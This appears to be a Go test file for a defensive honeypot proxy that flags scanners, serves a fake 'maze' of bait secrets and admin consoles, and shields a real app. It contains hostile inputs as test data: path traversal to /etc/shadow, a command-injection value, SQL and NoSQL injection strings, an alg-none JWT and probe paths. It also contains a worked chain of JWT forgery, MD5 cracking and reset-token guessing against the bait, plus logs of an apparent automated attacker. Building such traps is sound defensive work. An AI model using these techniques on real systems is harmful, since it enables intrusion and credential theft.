func TestNodeMazeNeverMentionsPHP(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	st, _ := stackFor("node")
	m.setStack(st)
	for _, p := range []string{"/internal/portal/", "/backup/", "/backup/old/", "/backup/notes.txt", "/backup/deploy.sh", "/backup/.env", "/backup/db/users.sql",
		"/internal/portal/admin/", "/admin-legacy/", "/internal/portal/download?file=../../../../etc/shadow", "/internal/portal/view?page=../../app.js",
		"/api/v2/internal/diagnostics/ping?host=" + url.QueryEscape("127.0.0.1; id; ls; pwd")} {
		rec := httptest.NewRecorder()
		r := httptest.NewRequest("GET", p, nil)
		m.serve(rec, r, nil, payloadKind(r.URL.Path, r.URL.RawQuery, nil))
		all := strings.ToLower(rec.Body.String() + rec.Header().Get("Location") + rec.Header().Get("X-Powered-By"))
		if strings.Contains(all, "php") || strings.Contains(all, "www-data") {
			t.Errorf("%s mentions PHP: %s %q", p, rec.Header().Get("Location"), rec.Body.String())
		}
	}
}

// Behind an Express app, the maze crashes like Express.
func TestMazeClaimsTheAppsStack(t *testing.T) {
	s, _, front := setup(t)
	get(t, front.URL, "/", browser)
	if s.maze.s().Name != "node" {
		t.Fatalf("stack: %+v", *s.maze.s())
	}
	_, body := get(t, front.URL, "/.env", "sqlmap/1.8")
	if !strings.Contains(body, "NODE_ENV=production") {
		t.Fatalf("an Express app's .env: %q", body)
	}
	// Once the maze has spoken, its stack stays.
	if s.maze.adoptStack("java") {
		t.Fatal("stack changed after the maze answered")
	}
}

// RFC 6238's own test vector: SHA-1, T=59 gives 94287082, of which 287082.
func TestTOTPMatchesTheRFC(t *testing.T) {
	secret := "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ" // base32 of "12345678901234567890"
	if got := totp(secret, time.Unix(59, 0)); got != "287082" {
		t.Fatalf("totp = %s, want 287082", got)
	}
}

// An agent that follows the ops chain solves five different locks, each with
// a key found behind the one before, and is never short of a next one.
func TestOpsChainCanBePlayedThrough(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	now := time.Date(2026, 12, 14, 12, 0, 0, 0, time.UTC)
	m.now = func() time.Time { return now }
	jar := map[string]*http.Cookie{} // console path -> its session
	do := func(method, p string, form url.Values, bearer string) *httptest.ResponseRecorder {
		t.Helper()
		var body []byte
		if form != nil {
			body = []byte(form.Encode())
		}
		r := httptest.NewRequest(method, p, bytes.NewReader(body))
		if form != nil {
			r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
		if bearer != "" {
			r.Header.Set("Authorization", "Bearer "+bearer)
		}
		for path, c := range jar {
			if strings.HasPrefix(p, path) || path == "/" {
				r.AddCookie(c)
			}
		}
		rec := httptest.NewRecorder()
		m.serve(rec, r, body, payloadKind(r.URL.Path, r.URL.RawQuery, body))
		for _, c := range rec.Result().Cookies() {
			jar[cmp.Or(c.Path, "/")] = c
		}
		return rec
	}
	find := func(re, s string) []string {
		t.Helper()
		mm := regexp.MustCompile(re).FindStringSubmatch(s)
		if mm == nil {
			t.Fatalf("no %s in:\n%s", re, s)
		}
		return mm
	}
	cell := func(s string) string { return strings.TrimSuffix(strings.TrimPrefix(s, "<code>"), "</code>") }

	// The way in: the leaked admin password opens the portal.
	env := do("GET", "/backup/.env", nil, "").Body.String()
	user, pass := find(`ADMIN_DEFAULT_USER=(\S+)`, env)[1], find(`ADMIN_DEFAULT_PASSWORD=(\S+)`, env)[1]
	if rec := do("POST", "/internal/portal/login", url.Values{"username": {user}, "password": {pass}}, ""); rec.Code != 200 {
		t.Fatalf("portal login: %d", rec.Code)
	}
	page := do("GET", "/internal/portal/admin/", nil, "").Body.String()

	for n := 0; n < len(opsLocks); n++ {
		base := stagePath(n)
		if rec := do("GET", base, nil, ""); rec.Code != 200 || strings.Contains(rec.Body.String(), "Stored secrets") {
			t.Fatalf("console %d should be locked: %d", n, rec.Code)
		}
		switch lock := stageLock(n); lock {
		case "totp":
			row := find(`<td><a href="`+base+`">[^<]+</a></td><td>([^<]+)</td><td>([^<]+)</td><td>(<code>[^<]+</code>)</td>`, page)
			code := totp(cell(row[3]), now.Add(-50*time.Second)) // computed a while ago
			if rec := do("POST", base+"login", url.Values{"username": {row[1]}, "password": {row[2]}, "otp": {"000000"}}, ""); !strings.Contains(rec.Body.String(), "verification code") {
				t.Fatalf("a wrong code should be told apart: %s", rec.Body.String())
			}
			do("POST", base+"login", url.Values{"username": {row[1]}, "password": {row[2]}, "otp": {code}}, "")
		case "enc":
			file := find(`href="([^"]+\.enc)"`, page)[1]
			phrase := cell(find(`Passphrase</td><td>(<code>[^<]+</code>)`, page)[1])
			plain := opensslDecrypt(t, do("GET", file, nil, "").Body.Bytes(), phrase)
			do("POST", base+"login", url.Values{"username": {find(`username=(\S+)`, plain)[1]}, "password": {find(`password=(\S+)`, plain)[1]}}, "")
		case "jwt":
			tok := cell(find(`(<code>ey[^<]+</code>)`, page)[1])
			if rec := do("GET", base, nil, tok); rec.Code == 200 && strings.Contains(rec.Body.String(), "Stored secrets") {
				t.Fatal("the viewer token alone should not open the console")
			}
			parts := strings.Split(tok, ".")
			secret := ""
			for _, w := range weakWords { // the wordlist attack
				if hs256(w, parts[0]+"."+parts[1]) == parts[2] {
					secret = w
				}
			}
			if secret == "" {
				t.Fatal("weak secret not in the wordlist")
			}
			claims, _ := base64.RawURLEncoding.DecodeString(parts[1])
			forged := b64url(strings.Replace(string(claims), `"role":"viewer"`, `"role":"admin"`, 1))
			forged = parts[0] + "." + forged + "." + hs256(secret, parts[0]+"."+forged)
			if rec := do("GET", base, nil, forged); !strings.Contains(rec.Body.String(), "Stored secrets") {
				t.Fatalf("forged admin token should open console %d: %d %s", n, rec.Code, rec.Body.String())
			}
			do("POST", base+"login", url.Values{"token": {forged}}, "") // and a session for its files
		case "md5":
			csv := do("GET", find(`href="([^"]+-users\.csv)"`, page)[1], nil, "").Body.String()
			row := find(`\d+,([^,]+),[^,]+,([0-9a-f]{32}),admin,`, csv)
			cracked := ""
			for _, w := range weakWords {
				if md5hex(w) == row[2] {
					cracked = w
				}
			}
			do("POST", base+"login", url.Values{"username": {row[1]}, "password": {cracked}}, "")
		case "reset":
			src := do("GET", find(`href="([^"]+/src/reset\.\w+)"`, page)[1], nil, "").Body.String()
			if !strings.Contains(src, "md5") {
				t.Fatalf("reset source: %s", src)
			}
			ev := find(`password reset requested email=(\S+) console=\S+ requested_at=(\d+)`, page)
			token := md5hex(ev[1] + ":" + ev[2])
			reset := do("GET", base+"reset?email="+url.QueryEscape(ev[1])+"&token="+token, nil, "").Body.String()
			temp := cell(find(`Temporary password: (<code>[^<]+</code>)`, reset)[1])
			do("POST", base+"login", url.Values{"username": {strings.Split(ev[1], "@")[0]}, "password": {temp}}, "")
		default:
			t.Fatalf("unknown lock %q", lock)
		}
		page = do("GET", base, nil, "").Body.String()
		if !strings.Contains(page, "Stored secrets") {
			t.Fatalf("console %d (%s) did not open:\n%s", n, stageLock(n), page)
		}
	}
	// Five locks later, the next console is already waiting.
	if !strings.Contains(page, stagePath(len(opsLocks))) {
		t.Fatal("the chain should go on")
	}
}

// opsDecrypt opens an `openssl enc -aes-256-cbc -pbkdf2` file the way openssl
// does, and with openssl itself when it is installed.
func opensslDecrypt(t *testing.T, data []byte, pass string) string {
	t.Helper()
	if !bytes.HasPrefix(data, []byte("Salted__")) || len(data) < 32 {
		t.Fatalf("not an openssl file: %q", data)
	}
	kiv, _ := pbkdf2.Key(sha256.New, pass, data[8:16], 10000, 48)
	block, _ := aes.NewCipher(kiv[:32])
	ct := append([]byte(nil), data[16:]...)
	cipher.NewCBCDecrypter(block, kiv[32:]).CryptBlocks(ct, ct)
	plain := string(ct[:len(ct)-int(ct[len(ct)-1])])
	if path, err := exec.LookPath("openssl"); err == nil {
		cmd := exec.Command(path, "enc", "-d", "-aes-256-cbc", "-pbkdf2", "-k", pass)
		cmd.Stdin = bytes.NewReader(data)
		if out, err := cmd.Output(); err != nil || string(out) != plain {
			t.Fatalf("openssl disagrees: %v %q", err, out)
		}
	}
	return plain
}

// The consoles open to their puzzle only: the maze's other bugs don't work here.
func TestOpsConsolesOpenOnlyToTheirPuzzle(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	post := func(p string, form url.Values, bearer string) *httptest.ResponseRecorder {
		body := []byte(form.Encode())
		r := httptest.NewRequest("POST", p, bytes.NewReader(body))
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		if bearer != "" {
			r.Header.Set("Authorization", "Bearer "+bearer)
		}
		rec := httptest.NewRecorder()
		m.serve(rec, r, body, payloadKind(r.URL.Path, r.URL.RawQuery, body))
		return rec
	}
	sqli := url.Values{"username": {"admin' OR '1'='1'-- -"}, "password": {"x' OR '1'='1"}, "otp": {"123456"}}
	if rec := post(stagePath(0)+"login", sqli, ""); rec.Code != 401 || len(rec.Result().Cookies()) > 0 {
		t.Fatalf("SQL injection opened a console: %d", rec.Code)
	}
	jwtStage := slices.Index(opsLocks, "jwt")
	none := b64url(`{"alg":"none","typ":"JWT"}`) + "." + b64url(`{"sub":"x","role":"admin"}`) + "."
	if rec := post(stagePath(jwtStage)+"login", url.Values{"token": {none}}, ""); rec.Code != 401 || !strings.Contains(rec.Body.String(), "algorithm not allowed") {
		t.Fatalf("alg none: %d %s", rec.Code, rec.Body.String())
	}
	if rec := post(stagePath(jwtStage)+"login", url.Values{"token": {m.viewerToken(jwtStage)}}, ""); rec.Code != 403 || !strings.Contains(rec.Body.String(), "insufficient role: viewer") {
		t.Fatalf("viewer token: %d %s", rec.Code, rec.Body.String())
	}
	// Unknown consoles are ordinary maze.
	rec := httptest.NewRecorder()
	m.serve(rec, httptest.NewRequest("GET", opsBase+"no-such-console/", nil), nil, kindNone)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "Index of") {
		t.Fatalf("unknown console: %d", rec.Code)
	}
}

func TestOccasionalMissesNeverFlag(t *testing.T) {
	d := newDetector(6)
	now := time.Date(2026, 1, 1, 9, 0, 0, 0, time.UTC)
	d.now = func() time.Time { return now }
	// One stale bookmark, every day for two months.
	for range 60 {
		d.observe("10.0.0.1", "GET", "/old-link", "", browser, nil, nil)
		d.notFound("10.0.0.1", "/old-link")
		now = now.Add(24 * time.Hour)
	}
	// A whole office behind one address keeps loading the same broken image.
	for range 500 {
		d.observe("10.0.0.2", "GET", "/img/logo-2019.png", "", browser, nil, nil)
		d.notFound("10.0.0.2", "/img/logo-2019.png")
		now = now.Add(time.Second)
	}
	// Someone wanders through a few dead links an hour, all day.
	for i := range 100 {
		p := fmt.Sprintf("/blog/%d", i)
		d.observe("10.0.0.3", "GET", p, "", browser, nil, nil)
		d.notFound("10.0.0.3", p)
		now = now.Add(15 * time.Minute)
	}
	for _, c := range []string{"10.0.0.1", "10.0.0.2", "10.0.0.3"} {
		if d.isFlagged(c) {
			t.Errorf("%s flagged: %v", c, d.clients[c].Reasons)
		}
	}
	// A scanner walking a word list is still caught within a minute.
	for i := range 20 {
		p := fmt.Sprintf("/backup-%d.zip", i)
		d.observe("10.0.0.9", "GET", p, "", browser, nil, nil)
		d.notFound("10.0.0.9", p)
		now = now.Add(2 * time.Second)
	}
	if !d.isFlagged("10.0.0.9") {
		t.Errorf("enumeration not caught: score %d", d.clients["10.0.0.9"].Score)
	}
}

func TestProbePathsTheAppHasDontCount(t *testing.T) {
	d := newDetector(6)
	// A monitor polling the app's own Spring actuator all day.
	for range 1000 {
		d.observe("10.0.0.5", "GET", "/actuator/health", "", "Prometheus/2.53", nil, nil)
	}
	if d.isFlagged("10.0.0.5") {
		t.Fatalf("monitor flagged: %v", d.clients["10.0.0.5"].Reasons)
	}
	for _, p := range []string{"/actuator/env", "/.git/config", "/phpmyadmin"} {
		d.notFound("10.0.0.6", p)
	}
	if !d.isFlagged("10.0.0.6") {
		t.Fatalf("missing probe paths should count: %v", d.clients["10.0.0.6"].Reasons)
	}
}

func TestScoresFadeAndQuietClientsStartOver(t *testing.T) {
	d := newDetector(6)
	now := time.Date(2026, 1, 1, 9, 0, 0, 0, time.UTC)
	d.now = func() time.Time { return now }
	for i := range 13 { // 5 past the allowance: score 5, one short
		d.notFound("10.0.0.1", fmt.Sprintf("/x%d", i))
	}
	if got := d.clients["10.0.0.1"].Score; got != 5 {
		t.Fatalf("score %d, want 5", got)
	}
	now = now.Add(30 * time.Minute)
	d.observe("10.0.0.1", "GET", "/", "", browser, nil, nil)
	if got := d.clients["10.0.0.1"].Score; got != 2 {
		t.Fatalf("score after 30 quiet minutes %d, want 2", got)
	}

	d.observe("10.0.0.2", "GET", "/", "", "sqlmap/1.8", nil, nil)
	if !d.isFlagged("10.0.0.2") {
		t.Fatal("sqlmap not flagged")
	}
	now = now.Add(30 * time.Minute)
	if !d.isFlagged("10.0.0.2") {
		t.Fatal("a flag must not fade while the client is active")
	}
	now = now.Add(61 * time.Minute)
	if d.isFlagged("10.0.0.2") {
		t.Fatal("a client quiet for over an hour should start over")
	}
	if _, flagged := d.observe("10.0.0.2", "GET", "/", "", browser, nil, nil); flagged {
		t.Fatal("came back flagged after starting over")
	}
	d.Sweep()
	now = now.Add(2 * time.Hour)
	d.Sweep()
	if len(d.clients) != 0 {
		t.Fatalf("sweep kept %d quiet clients", len(d.clients))
	}
}

func TestAdminResetsAClient(t *testing.T) {
	s, _, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")
	if !s.det.isFlagged("127.0.0.1") {
		t.Fatal("sqlmap not flagged")
	}
	admin := httptest.NewServer(s.adminHandler())
	defer admin.Close()
	req, _ := http.NewRequest("POST", admin.URL+"/reset?client=127.0.0.1", nil)
	req.Header.Set("Origin", "https://evil.example")
	resp, _ := http.DefaultClient.Do(req)
	resp.Body.Close()
	if resp.StatusCode != 403 || !s.det.isFlagged("127.0.0.1") {
		t.Fatalf("a browser page reset a client: %d", resp.StatusCode)
	}
	resp, _ = http.Post(admin.URL+"/reset?client=127.0.0.1", "", nil)
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if !strings.Contains(string(b), `"forgotten": true`) || s.det.isFlagged("127.0.0.1") {
		t.Fatalf("reset failed: %s", b)
	}
	if code, body := get(t, front.URL, "/", browser); code != 200 || !strings.Contains(body, "app-root") {
		t.Fatalf("after reset the real app should answer: %d", code)
	}
	for _, p := range []string{"/healthz", "/readyz"} {
		resp, _ = http.Get(admin.URL + p)
		resp.Body.Close()
		if resp.StatusCode != 200 {
			t.Errorf("%s: %d", p, resp.StatusCode)
		}
	}
}

func TestTrustedProxyKeepsWhatItSaysAboutTheClient(t *testing.T) {
	for _, trust := range []bool{true, false} {
		_, app, front := setupWith(t, func(c *config) { c.trustXFF = trust })
		req, _ := http.NewRequest("GET", front.URL+"/echo", nil)
		req.Header.Set("User-Agent", browser)
		req.Header.Set("X-Forwarded-For", "203.0.113.9")
		req.Header.Set("X-Forwarded-Proto", "https")
		req.Header.Set("X-Forwarded-Host", "shop.example")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		h := app.hdr
		xff, proto, host := h.Get("X-Forwarded-For"), h.Get("X-Forwarded-Proto"), h.Get("X-Forwarded-Host")
		if trust && (xff != "203.0.113.9, 127.0.0.1" || proto != "https" || host != "shop.example") {
			t.Errorf("trusted proxy's headers lost: XFF %q, proto %q, host %q", xff, proto, host)
		}
		if !trust && (strings.Contains(xff, "203.0.113.9") || proto != "http" || host == "shop.example") {
			t.Errorf("untrusted client's claims passed on: XFF %q, proto %q, host %q", xff, proto, host)
		}
	}
}

func TestUntouchedAnswersKeepTheirHeaders(t *testing.T) {
	check := func(t *testing.T, front, method, p string) *http.Response {
		t.Helper()
		req, _ := http.NewRequest(method, front+p, nil)
		req.Header.Set("User-Agent", browser)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		return resp
	}
	_, _, front := setup(t)
	if r := check(t, front.URL, "GET", "/data.json"); r.Header.Get("Etag") != `"data-v1"` || r.Header.Get("Cache-Control") != "public, max-age=60" {
		t.Errorf("JSON answer lost its caching headers: %v", r.Header)
	}
	if r := check(t, front.URL, "HEAD", "/data.json"); r.ContentLength != int64(len(`{"items":[1,2,3]}`)) {
		t.Errorf("HEAD Content-Length %d", r.ContentLength)
	}
	if r := check(t, front.URL, "GET", "/"); r.Header.Get("Etag") != "" {
		t.Error("a baited page kept the ETag of the unbaited one")
	}
	_, _, observing := setupWith(t, func(c *config) { c.observe = true })
	if r := check(t, observing.URL, "GET", "/"); r.Header.Get("Etag") != `"home-v1"` {
		t.Errorf("observe mode changed the page's headers: %v", r.Header)
	}
}

func TestShieldCacheExpiresAndKeepsToItsBudget(t *testing.T) {
	c := newAnswerCache(10, time.Minute)
	now := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	c.now = func() time.Time { return now }
	c.put("/a", &cached{body: []byte("123456"), at: now})
	c.put("/b", &cached{body: []byte("123456"), at: now})
	if c.get("/a") == nil || c.get("/b") != nil {
		t.Fatal("budget not kept")
	}
	now = now.Add(2 * time.Minute)
	if c.get("/a") != nil {
		t.Fatal("stale answer replayed")
	}
	c.put("/b", &cached{body: []byte("123456"), at: now})
	if c.get("/b") == nil || c.bytes != 6 {
		t.Fatalf("room not reclaimed: %d bytes", c.bytes)
	}
}

func TestLogKeepsPeoplesSecretsOut(t *testing.T) {
	q := "code=4/0AbC&state=xyz&page=2&access_token=eyJ&q="
	if got := logQuery(q, kindNone, false); got != "code=***&state=***&page=2&access_token=***&q=" {
		t.Errorf("masked %q", got)
	}
	if got := logQuery("token=' OR 1=1--", kindSQLi, false); got != "token=' OR 1=1--" {
		t.Errorf("payload is evidence, keep it: %q", got)
	}
	if got := logQuery(q, kindNone, true); got != q {
		t.Errorf("flagged client's query should be kept: %q", got)
	}
}

// The SQL probes ARTEX sent in lab run 2, logged as they arrived. The first
// three reached the app before v0.4.1.
func TestLabRun2SQLProbesAreShielded(t *testing.T) {
	_, app, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")                // flagged
	get(t, front.URL, "/rest/products/search", browser) // known real, as /api/Products was
	for q, shield := range map[string]bool{
		"orderBy=name+||+'test'&limit=1":            true,
		"orderBy=name+FROM+Products--&limit=1":      true,
		"orderBy=name+HAVING+1=1&limit=10":          true,
		"orderBy=name%20DESC%20AND%201=1--&limit=1": true,
		"orderBy=Products.name&limit=1":             false,
	} {
		_, body := get(t, front.URL, "/rest/products/search?"+q, "curl/7.88.1")
		if shield && app.saw(q) {
			t.Errorf("%s reached the app", q)
		}
		if !shield && !app.saw(q) {
			t.Errorf("%s is no payload and should reach the app", q)
		}
		if !strings.Contains(body, "Apple Juice") {
			t.Errorf("%s: want the ordinary answer, got %q", q, body)
		}
	}
}

func TestQueryOperatorsInABody(t *testing.T) {
	if got := payloadKind("/rest/user/login", "", []byte(`{"email":{"$ne":null},"password":{"$ne":null}}`)); got != kindNoSQL {
		t.Fatalf("got %q", got)
	}
	if got := payloadKind("/rest/user/login", "", []byte("email%5B%24ne%5D=x&password%5B%24ne%5D=x")); got != kindNoSQL {
		t.Fatalf("form: got %q", got)
	}
}

// Lab run 3 (v0.4.1) tried MongoDB operators on a real endpoint after it was
// flagged, and they reached the app: v0.4.1 did not know them.
func TestLabRun3QueryOperatorsAreShielded(t *testing.T) {
	_, app, front := setup(t)
	get(t, front.URL, "/", "sqlmap/1.8")                // flagged
	get(t, front.URL, "/rest/products/search", browser) // known real, as /api/Products was
	for q, shield := range map[string]bool{
		"id[$gt]=0":        true,
		"id[$ne]=1":        true,
		"name[$regex]=.*":  true,
		"id[$exists]=true": true,
		"$where=1":         true,
		"id=1%20AND%20CAST((%27a%27%20AS%20INT))=1--": true,
		"skip=0&limit=5": false,
	} {
		_, body := get(t, front.URL, "/rest/products/search?"+q, "Python-urllib/3.11")
		if shield && app.saw(q) {
			t.Errorf("%s reached the app", q)
		}
		if !shield && !app.saw(q) {
			t.Errorf("%s is no payload and should reach the app", q)
		}
		if !strings.Contains(body, "Apple Juice") {
			t.Errorf("%s: want the ordinary answer, got %q", q, body)
		}
	}
}

// Some APIs take operators from their own pages (Strapi's filters[...][$gt]),
// so they must never flag a person, however many there are.
func TestQueryOperatorsNeverFlagPeople(t *testing.T) {
	s, app, front := setup(t)
	for i := range 40 {
		q := fmt.Sprintf("filters[price][$gt]=%d", i)
		if _, body := get(t, front.URL, "/rest/products/search?"+q, browser); !strings.Contains(body, "Apple Juice") || !app.saw(q) {
			t.Fatalf("request %d did not reach the app: %q", i, body)
		}
	}
	for c, st := range s.det.snapshot() {
		if st.Flagged || st.Score > 0 {
			t.Fatalf("%s: %+v", c, st)
		}
	}
}
